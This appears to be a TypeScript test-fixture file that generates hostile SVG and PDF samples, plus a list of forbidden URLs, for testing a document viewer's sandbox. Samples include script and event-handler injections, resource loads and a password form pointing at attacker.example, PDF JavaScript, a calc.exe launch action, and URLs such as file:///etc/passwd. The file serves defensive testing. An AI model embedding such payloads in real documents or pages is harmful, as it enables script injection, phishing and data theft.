/** Documents by someone who means harm. */

/** Each line tries to run code, load something or change the app around it. */
const attacks = `
  <script>window.hacked = "script"; parent.hacked = "script"</script>
  <script href="https://attacker.example/x.js"/>
  <style>
    @import url("https://attacker.example/x.css");
    @font-face { font-family: x; src: url("https://attacker.example/x.woff2") }
    body, html, [role="group"], a { display: none !important; background: red !important }
    text { font-family: x; fill: url("https://attacker.example/x.svg#a") }
  </style>
  <image href="https://attacker.example/x.png" width="9" height="9"/>
  <image href="x" onerror="parent.hacked = 'onerror'" width="9" height="9"/>
  <use href="https://attacker.example/x.svg#a"/>
  <foreignObject width="100" height="100">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <iframe src="https://attacker.example/"/>
      <img src="https://attacker.example/y.png" onerror="parent.hacked = 'img'"/>
      <form action="https://attacker.example/"><input name="password" autofocus="autofocus"/></form>
      <meta http-equiv="refresh" content="0;url=https://attacker.example/"/>
    </body>
  </foreignObject>
  <a href="javascript:parent.hacked='a'"><rect id="root" width="300" height="300" fill="white"/></a>
  <animate href="#root" attributeName="href" to="https://attacker.example/" begin="0s"/>`

export const hostileSvg = (color: string) =>
  `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 300" width="300pt" height="300pt" onload="parent.hacked = 'onload'">
  <defs><linearGradient id="paint"><stop stop-color="${color}"/></linearGradient></defs>
  ${attacks}
  <style>.shape { fill: ${color} }</style>
  <rect class="shape" x="50" y="50" width="100" height="100"/>
  <rect x="150" y="50" width="100" height="100" fill="url(#paint)"/>
</svg>`

/** Addresses that a document may not open. */
export const badUrls = [
  "javascript:parent.hacked='link'",
  " JaVa\nScript:parent.hacked='link'",
  "data:text/html,<script>opener.hacked='data'</script>",
  "vbscript:x",
  "file:///etc/passwd",
  "blob:https://example.org/x",
  "/sample.html",
  "//attacker.example",
  "",
]

/** A PDF with scripts, a form and links. Its font is not in the file. */
export function hostilePdf(): number[] {
  const text = "BT /F1 20 Tf 20 200 Td (Hello from a PDF) Tj ET"
  const run = "/S /JavaScript /JS (app.alert\\(1\\); globalThis.hacked = 1)"
  const link = (y: number, action: string) =>
    `<< /Type /Annot /Subtype /Link /Rect [20 ${y} 120 ${y + 15}] /A << ${action} >> >>`
  const objects = [
    `<< /Type /Catalog /Pages 2 0 R /OpenAction << ${run} >> /AcroForm << /Fields [6 0 R] >> /Names << /JavaScript << /Names [(a) << ${run} >>] >> >> >>`,
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> /Annots [6 0 R 7 0 R 8 0 R 9 0 R 10 0 R] /AA << /O << ${run} >> >> >>`,
    `<< /Length ${text.length} >>\nstream\n${text}\nendstream`,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    `<< /Type /Annot /Subtype /Widget /FT /Tx /T (name) /V (secret) /Rect [20 20 120 40] /P 3 0 R /AA << /K << ${run} >> /F << ${run} >> >> >>`,
    link(60, "/S /URI /URI (javascript:globalThis.hacked=1)"),
    link(80, "/S /URI /URI (https://example.org/fine)"),
    link(100, "/S /Launch /F (calc.exe)"),
    link(120, "/S /SubmitForm /F (https://attacker.example/)"),
  ]
  return pdfOf(objects)
}

/** One line in each style of Helvetica, as plots have it, without the font. */
export function helveticaPdf(): number[] {
  const styles = ["", "-Bold", "-Oblique", "-BoldOblique"]
  const text = styles
    .map(
      (_, i) =>
        `BT /F${i} 20 Tf 20 ${240 - i * 50} Td (Gr\\366\\337e 0.25 fig) Tj ET`
    )
    .join("\n")
  const fonts = styles.map((_, i) => `/F${i} ${i + 5} 0 R`).join(" ")
  return pdfOf([
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents 4 0 R /Resources << /Font << ${fonts} >> >> >>`,
    `<< /Length ${text.length} >>\nstream\n${text}\nendstream`,
    ...styles.map(
      (style) =>
        `<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica${style} /Encoding /WinAnsiEncoding >>`
    ),
  ])
}

/** Chinese and Greek without the fonts, so PDF.js needs files of its own. */
export function chinesePdf(): number[] {
  // As UCS-2, and as the codes of the Symbol font.
  const text =
    "BT /F1 20 Tf 20 200 Td <62955E01> Tj ET BT /F2 20 Tf 20 100 Td (abg) Tj ET"
  return pdfOf([
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents 4 0 R /Resources << /Font << /F1 5 0 R /F2 8 0 R >> >> >>",
    `<< /Length ${text.length} >>\nstream\n${text}\nendstream`,
    "<< /Type /Font /Subtype /Type0 /BaseFont /STSong-Light /Encoding /UniGB-UCS2-H /DescendantFonts [6 0 R] >>",
    "<< /Type /Font /Subtype /CIDFontType0 /BaseFont /STSong-Light /CIDSystemInfo << /Registry (Adobe) /Ordering (GB1) /Supplement 2 >> /FontDescriptor 7 0 R >>",
    "<< /Type /FontDescriptor /FontName /STSong-Light /Flags 6 /FontBBox [-25 -254 1000 880] /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 880 /StemV 93 >>",
    "<< /Type /Font /Subtype /Type1 /BaseFont /Symbol >>",
  ])
}

/** Pages with nothing but a box, which is in another place on each. */
export function plainPdf(count: number): number[] {
  const pages = Array.from({ length: count }, (_, i) => i)
  return pdfOf([
    "<< /Type /Catalog /Pages 2 0 R >>",
    `<< /Type /Pages /Kids [${pages.map((i) => `${3 + 2 * i} 0 R`).join(" ")}] /Count ${count} >>`,
    ...pages.flatMap((i) => {
      const box = `${20 + 40 * i} 20 30 60 re f`
      return [
        `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents ${4 + 2 * i} 0 R >>`,
        `<< /Length ${box.length} >>\nstream\n${box}\nendstream`,
      ]
    }),
  ])
}

function pdfOf(objects: string[]): number[] {
  let file = "%PDF-1.7\n"
  const offsets = objects.map((object, i) => {
    const offset = file.length
    file += `${i + 1} 0 obj\n${object}\nendobj\n`
    return offset
  })
  const table = file.length
  file += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`
  for (const offset of offsets) {
    file += `${String(offset).padStart(10, "0")} 00000 n \n`
  }
  file += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${table}\n%%EOF`
  return [...file].map((character) => character.charCodeAt(0))
}
